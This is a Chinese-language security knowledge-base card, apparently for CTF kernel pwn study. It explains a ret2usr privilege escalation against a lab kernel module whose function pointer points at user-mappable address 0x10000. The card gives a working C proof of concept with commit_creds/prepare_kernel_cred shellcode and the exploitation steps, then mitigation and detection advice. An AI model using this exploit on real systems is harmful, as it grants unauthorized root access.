---
id: binary-pwn-kernel-module-mmap-low-address-shellcode-ret2usr
title: 内核模块函数指针指向可映射低地址：mmap 0x10000 写入用户态 shellcode 的 ret2usr 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-module-mmap-low-address-shellcode-ret2usr
aliases:
- 空指针解引用内核模块提权
- my_funptr 0x10000
- null_dereference 模块
- ret2usr 低地址映射
- 内核执行用户页 shellcode
- mmap MAP_FIXED 内核提权
tags:
- kernel
- pwn
- mmap
- ret2usr
- shellcode
- function-pointer
- commit-creds
- privilege-escalation
- smep
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V851
  verified_at: '2026-11-16T08:07:52+08:00'
  notes: 已对照原文与7张图片核对：0x10000 低地址 mmap+MAP_FIXED、null_dereference 模块 /proc 0666、nokaslr 下 commit_creds/prepare_kernel_cred 硬编码、shellcode 字节与 PoC 一致、insmod/su test/id uid=1000→root 截图一致；已把『write 正常返回』修正为截图实际返回值被破坏（0x810b9810）。dedup 为 new，与 RWX vmalloc/ret2dir/ioctl 卡非同链；未执行 PoC
---

## 一句话结论

内核模块把全局函数指针初始化为 `0x10000`（而非 0，以绕开 `MMAP_MIN_ADDR`），并在 `/proc` 设备的 write 处理函数中直接调用它；普通用户用 `MAP_FIXED` 在 `0x10000` 映射可执行页并写入 `commit_creds(prepare_kernel_cred(0))` shellcode，写设备触发后内核在 ring 0 执行用户页代码（ret2usr），当前进程获得 root，随后 `system("/bin/sh")` 即得到 root shell。

## 原理

- **为什么指针是 0x10000 而不是 0**：Linux 默认 `mmap_min_addr` 为 65536，普通用户无法在 0 地址建立映射，空指针解引用会直接 oops；把函数指针改成 `0x10000`（即 65536）后，普通用户就可在该地址建立映射，从而控制内核将要调用的“函数地址”。
- **漏洞模块**：模块在 `/proc` 下创建 `test_kernel_npd`（权限 0666），write 处理函数不做任何校验，直接 `my_funptr()`；`my_funptr` 是初始化为 `0x10000` 的全局函数指针，于是调用目标完全由用户页内容决定。
- **用户页可执行**：`mmap(0x10000, 4096, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_FIXED|MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)` 把 shellcode 放在该地址；`MAP_FIXED` 保证映射落在 `0x10000`。
- **ret2usr 为什么成立**：未启用 SMEP 时，CPU 允许 CPL0 执行用户页；模块在 ring 0 调用 `0x10000`，控制流进入用户映射的 shellcode。SMAP 只限制内核访问用户数据，不阻止执行用户代码，因此不构成阻碍。
- **shellcode**：`xor rdi,rdi` 后调用 `prepare_kernel_cred(0)` 生成 root cred，再调用 `commit_creds(rax)` 应用到当前进程；执行完 `ret` 返回模块的 write 调用点（原文截图中 write 返回值被 shellcode 破坏为 `0x810b9810`，但不影响提权），当前进程已是 root。
- **地址来源**：测试环境使用 `nokaslr`，`commit_creds`、`prepare_kernel_cred` 地址固定，可从 `vmlinux` 反汇编/符号表取得（文章用 IDA 在 `vmlinux` 中定位），也可从 `/proc/kallsyms`、调试器获取。
- **边界**：该链依赖内核可执行用户映射页；目标启用 SMEP 时执行用户页会触发 page fault，需要改用内核 ROP、`native_write_cr4` 清 SMEP 或其它原语。

## 触发条件

- 已加载存在缺陷的内核模块：write/ioctl 等入口调用函数指针，且指针值是一个用户可映射的低地址（如 `0x10000`）。
- 设备文件对普通用户可读写（文章为 `proc_create(..., 0666, ...)`）。
- 内核未启用 SMEP（QEMU 默认 CPU 通常不带 `+smep`），或攻击者能绕过 SMEP。
- 内核符号地址已知或可推导（`nokaslr`、`/proc/kallsyms`、vmlinux 符号表）。

## 利用步骤

1. 装载缺陷模块并切换到普通用户（文章用 `insmod null_dereference.ko` 后 `su test`，`id` 显示 uid=1000）。
2. 从 `vmlinux`（IDA/符号表）或 `/proc/kallsyms` 取得 `prepare_kernel_cred` 与 `commit_creds` 地址。
3. 用 `mmap` 在 `0x10000` 映射一页 `PROT_READ|PROT_WRITE|PROT_EXEC`，`MAP_FIXED` 固定地址，写入内核 shellcode。
4. `open("/proc/test_kernel_npd", O_RDWR)`，`write` 任意内容触发 write 处理函数中的 `my_funptr()`。
5. 控制流在 ring 0 执行 shellcode，当前进程 cred 被替换为 root；`write` 返回后执行 `system("/bin/sh")`，`id` 显示 uid=0。

## PoC

文章 PoC（地址按目标内核替换；shellcode 机器码为 `prepare_kernel_cred(0)` + `commit_creds`）：

```c
#include <sys/mman.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

unsigned char* mypoc = "\x48\x31\xff"                       /* xor rdi,rdi */
                       "\x48\xc7\xc3\x00\x9c\x0b\x81"       /* mov rbx, 0xffffffff810b9c00 (prepare_kernel_cred) */
                       "\xff\xd3"                           /* call rbx */
                       "\x48\xc7\xc3\x10\x98\x0b\x81"       /* mov rbx, 0xffffffff810b9810 (commit_creds) */
                       "\xff\xd3"                           /* call rbx */
                       "\xc3";                              /* ret */

int main(void) {
    void* addr0 = mmap((void*)0x10000, 4096,
                       PROT_READ | PROT_WRITE | PROT_EXEC,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (addr0 == MAP_FAILED) { perror("mmap"); return 1; }
    memcpy(addr0, mypoc, 24);

    int mfd = open("/proc/test_kernel_npd", O_RDWR);
    write(mfd, "run shellcode", 14);   /* 触发 my_funptr()，ring0 执行用户页 shellcode */

    system("/bin/sh");
    return 0;
}
```

说明：硬编码地址来自 `nokaslr` 的测试内核（文章为 `prepare_kernel_cred=0xffffffff810b9c00`、`commit_creds=0xffffffff810b9810`），实际使用需按目标 vmlinux 重新确认；PoC 未在本机执行。

## 变体与关联

- 变体：模块通过 ioctl 把用户参数当函数指针调用时，若该参数必须是内核地址（SMEP 下），改用模块内提权函数或内核 ROP，见 [binary-pwn-kernel-module-ioctl-user-function-pointer-call]。
- 变体：模块分配 RWX 内核页并把用户数据拷入后 call，见 [binary-pwn-kernel-rwx-vmalloc-user-shellcode-exec]；本卡的执行页在用户地址空间，依赖 SMEP 关闭。
- 变体：堆溢出把 `seq_operations->start` 改成用户页 shellcode 地址的 ret2usr，见 [binary-pwn-kernel-kqueue-maxentries-intwrap-seqops-ret2usr]。
- 变体：SMEP 开启时可用 `native_write_cr4` 清 CR4.SMEP 的内核 ROP 或直接在内核页构造代码。
- 关联：[binary-pwn-kernel-qemu-initramfs-gdb-workflow]（QEMU/GDB 调试环境与 nokaslr 参数）。
- 边界：`mmap_min_addr` 大于 0x10000 时低地址映射失败；模块指针若被校验为内核地址区间则不成立。

## 检测与防御

- 代码审计：禁止把固定常量/用户可控值当函数指针调用；模块入口应使用内部固定函数表并校验参数。
- 缓解：启用 SMEP/SMAP（`-cpu ...,+smep,+smap` 或硬件支持），保持 `mmap_min_addr` 非零，开启 KASLR；模块签名与 kernel lockdown 阻止加载可疑模块。
- 检测：进程在低固定地址（如 0x10000）建立 RWX 映射并随后 write 到 `/proc` 设备；内核 oops/页错误栈中出现执行用户地址；异常模块加载与 `/proc` 0666 设备。
- 响应：卸载可疑模块；生产环境禁用不必要模块与调试接口。
